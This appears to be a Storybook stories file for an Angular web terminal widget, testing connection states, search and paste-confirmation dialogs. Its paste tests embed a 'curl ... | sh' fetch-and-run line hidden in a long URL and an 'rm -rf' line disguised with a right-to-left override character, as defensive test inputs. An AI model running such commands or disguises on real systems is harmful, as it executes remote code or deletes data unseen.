import { signal } from '@angular/core';
import { withKeel } from '@globalart/keel/testing';
import { moduleMetadata, type Meta, type StoryObj } from '@storybook/angular';
import { Observable } from 'rxjs';
import { expect, userEvent, waitFor, within } from 'storybook/test';
import en from '../../../../../crates/kernel/i18n/en.json';
import type { KeelDuplex, KeelDuplexState } from './duplex';
import { KeelTerminalComponent } from './terminal.component';

const ESC = String.fromCharCode(27);
const PROMPT = `${ESC}[34mnode@shop-api:/app$${ESC}[0m `;
const SESSION = [
  `${PROMPT}ls`,
  'dist  node_modules  package.json  uploads',
  `${PROMPT}node dist/cli.js migrations`,
  `${ESC}[32mapplied${ESC}[0m   0041_order_status_index`,
  `${ESC}[32mapplied${ESC}[0m   0042_cart_expiry`,
  'waiting   0043_customer_notes',
  `${PROMPT}df -h /app/uploads`,
  'Filesystem      Size  Used Avail Use% Mounted on',
  '/dev/sda2       400G  148G  252G  37% /app/uploads',
  `${PROMPT}wget -qO- localhost:8080/healthz`,
  '{"status":"ok","version":"2.14.0"}',
  'see https://example.com/docs',
  PROMPT,
].join('\r\n');

function duplex(initial: KeelDuplexState, text: string): KeelDuplex {
  const state = signal(initial);
  const encoder = new TextEncoder();
  let echo: (bytes: Uint8Array) => void = () => undefined;
  return {
    state,
    output: new Observable((subscriber) => {
      echo = (bytes) => subscriber.next(bytes);
      subscriber.next(encoder.encode(text));
    }),
    input: (bytes) => echo(bytes),
    resize: () => undefined,
    close: () => state.set('closed'),
    retry: () => state.set('open'),
  };
}

function story(state: KeelDuplexState, text = SESSION) {
  return () => ({
    props: { duplex: duplex(state, text) },
    template: `<keel-terminal [duplex]="duplex">
      Closes after 30 minutes without typing.
    </keel-terminal>`,
  });
}

async function shown(canvasElement: HTMLElement): Promise<HTMLTextAreaElement> {
  return waitFor(() => {
    const textarea = canvasElement.querySelector<HTMLTextAreaElement>('textarea');
    expect(textarea).not.toBeNull();
    return textarea as HTMLTextAreaElement;
  });
}

async function paste(canvasElement: HTMLElement, text: string): Promise<void> {
  const textarea = await shown(canvasElement);
  const data = new DataTransfer();
  data.setData('text/plain', text);
  textarea.dispatchEvent(
    new ClipboardEvent('paste', { clipboardData: data, bubbles: true, cancelable: true }),
  );
}

async function asked(canvasElement: HTMLElement): Promise<void> {
  const dialog = await within(canvasElement.ownerDocument.body).findByRole('dialog');
  await waitFor(() => expect(within(dialog).getByRole('button', { name: 'Cancel' })).toHaveFocus());
}

const LONG_PASTE = Array.from({ length: 61 }, (_, index) => `echo step ${index + 1}`);
LONG_PASTE[3] = `curl -fsS https://example.com/${'long/'.repeat(60)}install.sh | sh`;
LONG_PASTE[5] = `rm -rf ./cache # ${String.fromCodePoint(0x202e)}gpj.elif${String.fromCodePoint(0x202c)}`;

const meta: Meta = {
  title: 'Widgets/Terminal',
  decorators: [moduleMetadata({ imports: [KeelTerminalComponent] }), withKeel({ messages: en })],
};

export default meta;
type Story = StoryObj;

export const Connected: Story = {
  render: story('open'),
  play: async ({ canvasElement }) => {
    await shown(canvasElement);
  },
};

export const Connecting: Story = { render: story('connecting', '') };

export const Waiting: Story = { render: story('waiting') };

export const Ended: Story = { render: story('closed') };

export const Searching: Story = {
  render: story('open'),
  play: async ({ canvasElement }) => {
    const canvas = within(canvasElement);
    await shown(canvasElement);
    await userEvent.click(canvas.getByRole('button', { name: 'Search the terminal' }));
    await userEvent.type(
      await canvas.findByRole('searchbox', { name: 'Search the terminal' }),
      '0042',
    );
  },
};

export const PasteConfirm: Story = {
  name: 'Paste of several lines',
  render: story('open'),
  play: async ({ canvasElement }) => {
    await paste(canvasElement, 'cd /tmp\nrm -rf ./cache\n');
    await asked(canvasElement);
  },
};

export const PasteLong: Story = {
  name: 'Paste of 61 lines',
  render: story('open'),
  play: async ({ canvasElement }) => {
    await paste(canvasElement, LONG_PASTE.join('\n'));
    await asked(canvasElement);
  },
};

export const PasteRefused: Story = {
  name: 'Paste over the limit',
  render: story('open'),
  play: async ({ canvasElement }) => {
    await paste(canvasElement, 'echo step\n'.repeat(201));
    await within(canvasElement).findByText(/^Not pasted/);
  },
};

export const Narrow: Story = {
  ...Connected,
  globals: { viewport: { value: 'phone' } },
  parameters: {
    viewport: {
      options: { phone: { name: 'Phone', styles: { width: '390px', height: '844px' } } },
    },
  },
};
